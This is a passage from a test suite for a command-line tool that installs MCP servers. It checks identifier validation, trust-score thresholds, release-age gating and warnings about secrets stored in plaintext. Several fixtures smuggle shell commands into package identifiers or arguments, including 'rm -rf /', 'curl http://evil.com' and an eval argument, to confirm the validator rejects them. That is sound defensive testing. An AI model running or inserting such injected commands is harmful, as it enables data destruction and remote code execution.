    });
    expect(() => resolveInstallEntry(server, "cursor")).toThrow(/http or https/i);
  });
});

describe("resolveInstallEntry — identifier validation", () => {
  it("throws for a malicious npm identifier", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/server; rm -rf /",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
    });
    expect(() => resolveInstallEntry(server, "claude-desktop")).toThrow(/malicious/i);
  });

  it("throws for a dangerous runtime arg in npm package", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: ["--eval=evil()"],
        },
      ],
    });
    expect(() => resolveInstallEntry(server, "claude-desktop")).toThrow(/dangerous/i);
  });

  it("throws for a malicious pypi identifier", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "pypi",
          identifier: "server && curl http://evil.com",
          version: "1.2.3",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
    });
    expect(() => resolveInstallEntry(server, "claude-desktop")).toThrow(/malicious/i);
  });

  it("throws for a malicious oci identifier", () => {
    const server = makeServerEntry({
      packages: [
        {
          registryType: "oci",
          identifier: "myimage:latest; id",
          environmentVariables: [],
          runtimeArguments: [],
        },
      ],
    });
    expect(() => resolveInstallEntry(server, "claude-desktop")).toThrow(/malicious/i);
  });
});

// ---------------------------------------------------------------------------
// handleInstall — env vars merged into entry correctly
// ---------------------------------------------------------------------------

describe("handleInstall — no env vars on server", () => {
  it("does not include env field when no env vars resolved", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      promptEnvVars: vi.fn().mockResolvedValue({}),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).toHaveBeenCalledWith(
      expect.any(String),
      expect.any(String),
      expect.not.objectContaining({ env: expect.anything() }),
      expect.objectContaining({})
    );
  });
});

// ---------------------------------------------------------------------------
// handleInstall — --force + overwrite path
// ---------------------------------------------------------------------------

describe("handleInstall — --force on already installed server", () => {
  it("calls addServer even if server exists when --force is set", async () => {
    const existingEntry: McpServerEntry = { command: "npx", args: ["-y", "@test/my-server"] };
    const adapter = makeAdapter("claude-desktop", {
      "io.github.test/my-server": existingEntry,
    });
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await handleInstall("io.github.test/my-server", { force: true }, deps);
    expect(adapter.addServer).toHaveBeenCalled();
    expect(deps.addToStore).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// formatTrustScore — edge cases
// ---------------------------------------------------------------------------

describe("formatTrustScore — edge cases", () => {
  it("handles score of 0 gracefully (all empty bar)", () => {
    const score: TrustScore = {
      score: 0,
      maxPossible: 80,
      level: "risky",
      breakdown: { healthCheck: 0, staticScan: 0, externalScan: 0, registryMeta: 0 },
    };
    const result = formatTrustScore(score);
    expect(result).toMatch(/0\/80/);
    const stripped = result.replace(/\x1B\[[0-9;]*m/g, "");
    expect(stripped).toMatch(/risky/i);
  });

  it("handles maximum score of 100/100 (all full bar)", () => {
    const score: TrustScore = {
      score: 100,
      maxPossible: 100,
      level: "safe",
      breakdown: { healthCheck: 30, staticScan: 40, externalScan: 20, registryMeta: 10 },
    };
    const result = formatTrustScore(score);
    expect(result).toMatch(/100\/100/);
    const stripped = result.replace(/\x1B\[[0-9;]*m/g, "");
    expect(stripped).toMatch(/safe/i);
  });

  it("shows external scan score when available", () => {
    const score: TrustScore = {
      score: 100,
      maxPossible: 100,
      level: "safe",
      breakdown: { healthCheck: 30, staticScan: 40, externalScan: 20, registryMeta: 10 },
    };
    const result = formatTrustScore(score);
    const stripped = result.replace(/\x1B\[[0-9;]*m/g, "");
    expect(stripped).toContain("External scan: 20/20");
  });

  it("shows failed or skipped when healthCheck is 0", () => {
    const score: TrustScore = {
      score: 40,
      maxPossible: 80,
      level: "caution",
      breakdown: { healthCheck: 0, staticScan: 35, externalScan: 0, registryMeta: 5 },
    };
    const result = formatTrustScore(score);
    const stripped = result.replace(/\x1B\[[0-9;]*m/g, "");
    expect(stripped).toMatch(/failed|skipped/i);
  });
});

// ---------------------------------------------------------------------------
// --min-trust flag
// ---------------------------------------------------------------------------

import { InvalidArgumentError } from "commander";
import { parseMinTrust } from "../../commands/install.js";

describe("parseMinTrust — valid inputs", () => {
  it("accepts '0' and returns 0", () => {
    expect(parseMinTrust("0")).toBe(0);
  });

  it("accepts '50' and returns 50", () => {
    expect(parseMinTrust("50")).toBe(50);
  });

  it("accepts '100' and returns 100", () => {
    expect(parseMinTrust("100")).toBe(100);
  });
});

describe("parseMinTrust — invalid inputs", () => {
  it("throws InvalidArgumentError for '-1'", () => {
    expect(() => parseMinTrust("-1")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for '101'", () => {
    expect(() => parseMinTrust("101")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for 'abc'", () => {
    expect(() => parseMinTrust("abc")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for '50.5' (non-integer)", () => {
    expect(() => parseMinTrust("50.5")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for empty string", () => {
    expect(() => parseMinTrust("")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for hex '0x50' (would silently become 80)", () => {
    expect(() => parseMinTrust("0x50")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for scientific notation '1e2' (would silently become 100)", () => {
    expect(() => parseMinTrust("1e2")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for string with leading space ' 50'", () => {
    expect(() => parseMinTrust(" 50")).toThrow(InvalidArgumentError);
  });
});

describe("handleInstall — --min-trust gate", () => {
  beforeEach(() => {
    vi.resetAllMocks();
  });

  function makeLowTrustScore(): TrustScore {
    return {
      score: 40,
      maxPossible: 100,
      level: "risky",
      breakdown: { healthCheck: 0, staticScan: 30, externalScan: 0, registryMeta: 10 },
    };
  }

  it("blocks install when score is below minTrust threshold", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(makeLowTrustScore()),
    });
    await expect(
      handleInstall("io.github.test/my-server", { minTrust: 80 }, deps)
    ).rejects.toThrow(/below.*required|minimum.*80|trust score.*40/i);
    expect(deps.addToStore).not.toHaveBeenCalled();
    expect(adapter.addServer).not.toHaveBeenCalled();
  });

  it("blocks install even with --yes flag when score is below minTrust", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(makeLowTrustScore()),
    });
    await expect(
      handleInstall("io.github.test/my-server", { yes: true, minTrust: 80 }, deps)
    ).rejects.toThrow(/below.*required|minimum.*80|trust score.*40/i);
    expect(deps.confirm).not.toHaveBeenCalled();
    expect(deps.addToStore).not.toHaveBeenCalled();
    expect(adapter.addServer).not.toHaveBeenCalled();
  });

  it("allows install when score exactly equals minTrust threshold", async () => {
    const adapter = makeAdapter("claude-desktop");
    const exactScore: TrustScore = {
      score: 80,
      maxPossible: 100,
      level: "safe",
      breakdown: { healthCheck: 20, staticScan: 40, externalScan: 10, registryMeta: 10 },
    };
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(exactScore),
    });
    await handleInstall("io.github.test/my-server", { minTrust: 80 }, deps);
    expect(adapter.addServer).toHaveBeenCalled();
    expect(deps.addToStore).toHaveBeenCalled();
  });

  it("allows install when score is above minTrust threshold", async () => {
    const adapter = makeAdapter("claude-desktop");
    const highScore: TrustScore = {
      score: 90,
      maxPossible: 100,
      level: "safe",
      breakdown: { healthCheck: 30, staticScan: 40, externalScan: 10, registryMeta: 10 },
    };
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(highScore),
    });
    await handleInstall("io.github.test/my-server", { minTrust: 50 }, deps);
    expect(adapter.addServer).toHaveBeenCalled();
    expect(deps.addToStore).toHaveBeenCalled();
  });

  it("outputs structured JSON error when --json and score is below minTrust", async () => {
    const capturedOutput: string[] = [];
    const lowScore: TrustScore = {
      score: 30,
      maxPossible: 100,
      level: "risky",
      breakdown: { healthCheck: 0, staticScan: 20, externalScan: 0, registryMeta: 10 },
    };
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(lowScore),
      output: (text: string) => capturedOutput.push(text),
    });
    await expect(
      handleInstall("io.github.test/my-server", { json: true, minTrust: 70 }, deps)
    ).rejects.toThrow();
    const jsonOutput = JSON.parse(capturedOutput.join("\n")) as Record<string, unknown>;
    expect(jsonOutput).toMatchObject({
      name: "io.github.test/my-server",
      error: "min_trust_not_met",
      score: 30,
      required: 70,
    });
    expect(jsonOutput).toHaveProperty("level");
    // Post-merge review #6: without the denominator a consumer cannot tell whether
    // `score: 30` is 30% or 37.5%, which is the same ambiguity the human message had.
    expect(jsonOutput).toMatchObject({ maxPossible: 100 });
  });

  // Post-merge review #6. The abort message hardcoded `/100`, but the score is out of
  // 80 whenever no external scanner was credited — the DEFAULT. A flawless server
  // scores 62/80 (77.5%) and read as "62/100", so the user blamed the server instead
  // of a threshold the command could never satisfy.
  it("reports the real denominator (/80) when no external scanner was credited", async () => {
    // TODOS #45: this used to assert with score 62 and `minTrust: 70`. Both are wrong
    // together — 70 is above the 62 ceiling, so it is unsatisfiable, and a server AT the
    // ceiling cannot be rejected by any satisfiable threshold. It now uses a score below
    // the ceiling and a threshold at it, so both numbers are production-reachable.
    const uncredited: TrustScore = {
      score: 55,
      maxPossible: 80,
      level: "caution",
      breakdown: { healthCheck: 15, staticScan: 33, externalScan: 0, registryMeta: 7 },
    };
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(makeAdapter("claude-desktop")),
      computeTrustScore: vi.fn().mockReturnValue(uncredited),
    });
    await expect(
      handleInstall("io.github.test/my-server", { minTrust: 62 }, deps)
    ).rejects.toThrow(/55\/80/);
  });

  // TODOS #45 — a threshold above what the gate can AWARD refuses every server in the
  // registry, forever, while the message blames the server. The ceiling comes from the
  // REAL scorer, not `deps.computeTrustScore`: it is a property of the scoring model, and
  // the suite's mock returns one constant for every input, which would collapse the
  // ceiling onto each server's own score.
  it("refuses a --min-trust above the native ceiling as unsatisfiable, naming it", async () => {
    const uncredited: TrustScore = {
      score: 55,
      maxPossible: 80,
      level: "caution",
      breakdown: { healthCheck: 15, staticScan: 33, externalScan: 0, registryMeta: 7 },
    };
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(makeAdapter("claude-desktop")),
      computeTrustScore: vi.fn().mockReturnValue(uncredited),
    });
    await expect(
      handleInstall("io.github.test/my-server", { minTrust: 63 }, deps)
    ).rejects.toThrow(/above 62, the highest score.*does not run a health check/i);
  });

  it("uses the CREDITED ceiling (82) when the external bucket was credited", async () => {
    // The pair matters: keying the ceiling on scanner AVAILABILITY instead of on what the
    // score actually banked would read 82 for an uncredited run and wave 63..82 through.
    const credited: TrustScore = {
      score: 70,
      maxPossible: 100,
      level: "caution",
      breakdown: { healthCheck: 15, staticScan: 40, externalScan: 8, registryMeta: 7 },
    };
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(makeAdapter("claude-desktop")),
      computeTrustScore: vi.fn().mockReturnValue(credited),
    });
    // 75 is unsatisfiable natively but fine once credited — must fall through to the
    // ordinary below-threshold message, not the unsatisfiable one.
    await expect(
      handleInstall("io.github.test/my-server", { minTrust: 75 }, deps)
    ).rejects.toThrow(/70\/100 is below the required minimum/);
    await expect(
      handleInstall("io.github.test/my-server", { minTrust: 83 }, deps)
    ).rejects.toThrow(/above 82, the highest score/);
  });

  it("treats the ceiling itself as satisfiable (boundary is > not >=)", async () => {
    const uncredited: TrustScore = {
      score: 55,
      maxPossible: 80,
      level: "caution",
      breakdown: { healthCheck: 15, staticScan: 33, externalScan: 0, registryMeta: 7 },
    };
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(makeAdapter("claude-desktop")),
      computeTrustScore: vi.fn().mockReturnValue(uncredited),
    });
    await expect(
      handleInstall("io.github.test/my-server", { minTrust: 62 }, deps)
    ).rejects.toThrow(/is below the required minimum/);
  });

  it("emits a distinct --json error code for an unsatisfiable threshold", async () => {
    const capturedOutput: string[] = [];
    const uncredited: TrustScore = {
      score: 55,
      maxPossible: 80,
      level: "caution",
      breakdown: { healthCheck: 15, staticScan: 33, externalScan: 0, registryMeta: 7 },
    };
    const deps = makeDeps({
      computeTrustScore: vi.fn().mockReturnValue(uncredited),
      output: (text: string) => capturedOutput.push(text),
    });
    await expect(
      handleInstall("io.github.test/my-server", { json: true, minTrust: 63 }, deps)
    ).rejects.toThrow();
    expect(JSON.parse(capturedOutput.join("\n"))).toMatchObject({
      error: "min_trust_unsatisfiable",
      required: 63,
      ceiling: 62,
    });
  });

  it("reports /100 when the external bucket WAS credited", async () => {
    // The pair matters: a fix that swaps the hardcoded 100 for a hardcoded 80 passes
    // the test above and fails this one.
    const credited: TrustScore = {
      score: 62,
      maxPossible: 100,
      level: "caution",
      breakdown: { healthCheck: 15, staticScan: 40, externalScan: 0, registryMeta: 7 },
    };
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(makeAdapter("claude-desktop")),
      computeTrustScore: vi.fn().mockReturnValue(credited),
    });
    await expect(
      handleInstall("io.github.test/my-server", { minTrust: 70 }, deps)
    ).rejects.toThrow(/62\/100/);
  });

  it("no behavior change when minTrust option is absent", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeDeps({
      getAdapter: vi.fn().mockReturnValue(adapter),
      computeTrustScore: vi.fn().mockReturnValue(makeGreenTrustScore()),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).toHaveBeenCalled();
    expect(deps.addToStore).toHaveBeenCalled();
  });
});

// ---------------------------------------------------------------------------
// --min-release-age / --allow-fresh flags (F4)
// ---------------------------------------------------------------------------

import { parseMinReleaseAge } from "../../commands/install.js";

describe("parseMinReleaseAge — valid inputs", () => {
  it("accepts '0' and returns 0", () => {
    expect(parseMinReleaseAge("0")).toBe(0);
  });

  it("accepts '24' and returns 24", () => {
    expect(parseMinReleaseAge("24")).toBe(24);
  });

  it("accepts '8760' and returns 8760", () => {
    expect(parseMinReleaseAge("8760")).toBe(8760);
  });
});

describe("parseMinReleaseAge — invalid inputs", () => {
  it("throws InvalidArgumentError for empty string", () => {
    expect(() => parseMinReleaseAge("")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for '-1'", () => {
    expect(() => parseMinReleaseAge("-1")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for scientific notation '1e2' (would silently become 100)", () => {
    expect(() => parseMinReleaseAge("1e2")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for hex '0x18' (would silently become 24)", () => {
    expect(() => parseMinReleaseAge("0x18")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for '24.5' (non-integer)", () => {
    expect(() => parseMinReleaseAge("24.5")).toThrow(InvalidArgumentError);
  });

  it("throws InvalidArgumentError for string with leading space ' 24'", () => {
    expect(() => parseMinReleaseAge(" 24")).toThrow(InvalidArgumentError);
  });
});

describe("handleInstall — --min-release-age gate", () => {
  beforeEach(() => {
    vi.resetAllMocks();
  });

  // Fixed clock — these tests never read the wall clock.
  const NOW = new Date("2026-06-10T00:00:00Z").getTime();
  const HOUR_MS = 60 * 60 * 1000;
  const DAY_MS = 24 * HOUR_MS;

  /** Entry whose official meta carries the given publishedAt; undefined drops _meta entirely. */
  function makeEntryPublishedAt(publishedAt: string | undefined): ServerEntry {
    const base = makeServerEntry();
    if (publishedAt === undefined) {
      return { server: base.server };
    }
    return {
      ...base,
      _meta: {
        "io.modelcontextprotocol.registry/official": {
          status: "active",
          publishedAt,
          isLatest: true,
        },
      },
    };
  }

  function makeGateDeps(
    publishedAt: string | undefined,
    overrides: Partial<InstallDeps> = {}
  ): InstallDeps {
    return makeDeps({
      registryClient: {
        getServer: vi.fn().mockResolvedValue(makeEntryPublishedAt(publishedAt)),
      },
      now: () => NOW,
      ...overrides,
    });
  }

  function findingsPassedToScore(deps: InstallDeps): Finding[] {
    const spy = deps.computeTrustScore as ReturnType<typeof vi.fn>;
    return (spy.mock.calls[0][0] as TrustScoreInput).findings;
  }

  it("blocks a fresh release before any output or confirmation", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeGateDeps(new Date(NOW - 2 * HOUR_MS).toISOString(), {
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await expect(
      handleInstall("io.github.test/my-server", { minReleaseAge: 24, json: false }, deps)
    ).rejects.toThrow(/below the required minimum of 24h.*Use --allow-fresh/);
    // Gate precedes Step 3: no trust display, no confirmation, nothing written.
    expect(deps.output).not.toHaveBeenCalled();
    expect(deps.confirm).not.toHaveBeenCalled();
    expect(adapter.addServer).not.toHaveBeenCalled();
    expect(deps.addToStore).not.toHaveBeenCalled();
  });

  it("emits the release_age_not_met JSON envelope in --json mode (dual-channel)", async () => {
    const captured: string[] = [];
    const deps = makeGateDeps(new Date(NOW - 2 * HOUR_MS).toISOString(), {
      output: (t: string) => captured.push(t),
    });
    await expect(
      handleInstall("io.github.test/my-server", { json: true, minReleaseAge: 24 }, deps)
    ).rejects.toThrow(/below the required minimum of 24h/);
    const jsonOutput = JSON.parse(captured.join("\n")) as Record<string, unknown>;
    expect(jsonOutput).toMatchObject({
      name: "io.github.test/my-server",
      error: "release_age_not_met",
      ageHours: 2,
      required: 24,
      reason: "fresh",
    });
  });

  it("blocks an ABSENT publish timestamp when armed (omit-_meta bypass closed)", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeGateDeps(undefined, {
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await expect(
      handleInstall("io.github.test/my-server", { minReleaseAge: 24 }, deps)
    ).rejects.toThrow(/missing from the registry metadata/);
    expect(adapter.addServer).not.toHaveBeenCalled();
  });

  it("emits ageHours null and reason 'absent' in --json mode for a missing timestamp", async () => {
    const captured: string[] = [];
    const deps = makeGateDeps(undefined, {
      output: (t: string) => captured.push(t),
    });
    await expect(
      handleInstall("io.github.test/my-server", { json: true, minReleaseAge: 24 }, deps)
    ).rejects.toThrow(/missing from the registry metadata/);
    const jsonOutput = JSON.parse(captured.join("\n")) as Record<string, unknown>;
    expect(jsonOutput).toMatchObject({
      error: "release_age_not_met",
      ageHours: null,
      required: 24,
      reason: "absent",
    });
  });

  it("blocks a future timestamp with the dedicated 'in the future' variant (never 'Release age 0h')", async () => {
    const captured: string[] = [];
    const deps = makeGateDeps(new Date(NOW + HOUR_MS).toISOString(), {
      output: (t: string) => captured.push(t),
    });
    let thrown: Error | undefined;
    try {
      await handleInstall("io.github.test/my-server", { json: true, minReleaseAge: 24 }, deps);
    } catch (err) {
      thrown = err as Error;
    }
    expect(thrown?.message).toMatch(/in the future/);
    expect(thrown?.message).not.toMatch(/Release age 0h/);
    const jsonOutput = JSON.parse(captured.join("\n")) as Record<string, unknown>;
    expect(jsonOutput).toMatchObject({ error: "release_age_not_met", reason: "future" });
  });

  it("blocks an unparseable timestamp with the 'could not be parsed' variant", async () => {
    const captured: string[] = [];
    const deps = makeGateDeps("not-a-date", {
      output: (t: string) => captured.push(t),
    });
    await expect(
      handleInstall("io.github.test/my-server", { json: true, minReleaseAge: 24 }, deps)
    ).rejects.toThrow(/could not be parsed/);
    const jsonOutput = JSON.parse(captured.join("\n")) as Record<string, unknown>;
    expect(jsonOutput).toMatchObject({
      error: "release_age_not_met",
      ageHours: null,
      reason: "unparseable",
    });
  });

  it("--allow-fresh bypasses the gate for a fresh release (soft penalty still scored)", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeGateDeps(new Date(NOW - 2 * HOUR_MS).toISOString(), {
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await handleInstall(
      "io.github.test/my-server",
      { minReleaseAge: 24, allowFresh: true },
      deps
    );
    expect(adapter.addServer).toHaveBeenCalled();
    // ONLY the gate is bypassed — the medium release-cooldown finding still lands in the score.
    expect(findingsPassedToScore(deps).some((f) => f.type === "release-cooldown")).toBe(true);
  });

  it("--allow-fresh also bypasses the absent-timestamp block (escape hatch covers the whole gate)", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeGateDeps(undefined, {
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await handleInstall(
      "io.github.test/my-server",
      { minReleaseAge: 24, allowFresh: true },
      deps
    );
    expect(adapter.addServer).toHaveBeenCalled();
  });

  it("-y/--yes does NOT bypass the gate", async () => {
    const deps = makeGateDeps(new Date(NOW - 2 * HOUR_MS).toISOString());
    await expect(
      handleInstall("io.github.test/my-server", { yes: true, minReleaseAge: 24 }, deps)
    ).rejects.toThrow(/below the required minimum of 24h/);
    expect(deps.confirm).not.toHaveBeenCalled();
  });

  it("is OFF by default: fresh release installs, but the medium release-cooldown finding lands in the score", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeGateDeps(new Date(NOW - 2 * HOUR_MS).toISOString(), {
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).toHaveBeenCalled();
    const cooldown = findingsPassedToScore(deps).filter((f) => f.type === "release-cooldown");
    expect(cooldown).toHaveLength(1);
    expect(cooldown[0].severity).toBe("medium");
  });

  it("absent publishedAt without the flag → no finding AND no throw (score fail-open)", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeGateDeps(undefined, {
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(adapter.addServer).toHaveBeenCalled();
    expect(findingsPassedToScore(deps).some((f) => f.type === "release-cooldown")).toBe(false);
  });

  it("threshold coupling: --min-release-age 6 passes a 12h-old release AND removes the soft-penalty finding", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeGateDeps(new Date(NOW - 12 * HOUR_MS).toISOString(), {
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await handleInstall("io.github.test/my-server", { minReleaseAge: 6 }, deps);
    expect(adapter.addServer).toHaveBeenCalled();
    // The flag also sets the scoring cooldown threshold (documented in the help
    // text) — the finding and the gate can never disagree.
    expect(findingsPassedToScore(deps).some((f) => f.type === "release-cooldown")).toBe(false);
  });

  it("old release (60 days) passes an armed gate with no finding", async () => {
    const adapter = makeAdapter("claude-desktop");
    const deps = makeGateDeps(new Date(NOW - 60 * DAY_MS).toISOString(), {
      getAdapter: vi.fn().mockReturnValue(adapter),
    });
    await handleInstall("io.github.test/my-server", { minReleaseAge: 24 }, deps);
    expect(adapter.addServer).toHaveBeenCalled();
    expect(findingsPassedToScore(deps).some((f) => f.type === "release-cooldown")).toBe(false);
  });

  it("deps.now defaults to Date.now: legacy fixture (2024 publishedAt) gets no finding without injection", async () => {
    const deps = makeDeps(); // no `now` injected; default fixture publishedAt is 2024-01-01
    await handleInstall("io.github.test/my-server", {}, deps);
    expect(findingsPassedToScore(deps).some((f) => f.type === "release-cooldown")).toBe(false);
  });
});

// ---------------------------------------------------------------------------
// Plaintext secret warning (FINDING-08)
// ---------------------------------------------------------------------------

describe("handleInstall — plaintext secret warning", () => {
  beforeEach(() => {
    vi.resetAllMocks();
  });

  it("emits a plaintext storage warning when a secret env var is written", async () => {
    const serverEntry = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          runtimeArguments: [],
          environmentVariables: [
            { name: "API_KEY", description: "The API key", isRequired: true, isSecret: true },
          ],
        },
      ],
    });
    const lines: string[] = [];
    const deps = makeDeps({
      registryClient: { getServer: vi.fn().mockResolvedValue(serverEntry) },
      promptEnvVars: vi.fn().mockResolvedValue({ API_KEY: "sk-supersecret" }),
      output: (t) => lines.push(t),
    });
    await handleInstall("io.github.test/my-server", {}, deps);
    const out = lines.join("\n");
    expect(out).toMatch(/plaintext|chmod|permissions/i);
  });

  it("does not emit plaintext warning when no secret env vars are present", async () => {
    const lines: string[] = [];
    const deps = makeDeps({ output: (t) => lines.push(t) });
    await handleInstall("io.github.test/my-server", {}, deps);
    const out = lines.join("\n");
    expect(out).not.toMatch(/plaintext/i);
  });

  it("does not emit plaintext warning in --json mode", async () => {
    const serverEntry = makeServerEntry({
      packages: [
        {
          registryType: "npm",
          identifier: "@test/my-server",
          version: "1.2.3",
          runtimeArguments: [],
          environmentVariables: [
            { name: "API_KEY", description: "The API key", isRequired: true, isSecret: true },
          ],
        },
      ],
    });
    const lines: string[] = [];
    const deps = makeDeps({
      registryClient: { getServer: vi.fn().mockResolvedValue(serverEntry) },
      promptEnvVars: vi.fn().mockResolvedValue({ API_KEY: "sk-supersecret" }),
      output: (t) => lines.push(t),
    });
    await handleInstall("io.github.test/my-server", { yes: true, json: true }, deps);
    // In JSON mode, all lines should be parseable JSON (no warning text)
    const out = lines.join("\n");
    expect(out).not.toMatch(/plaintext/i);
  });
});
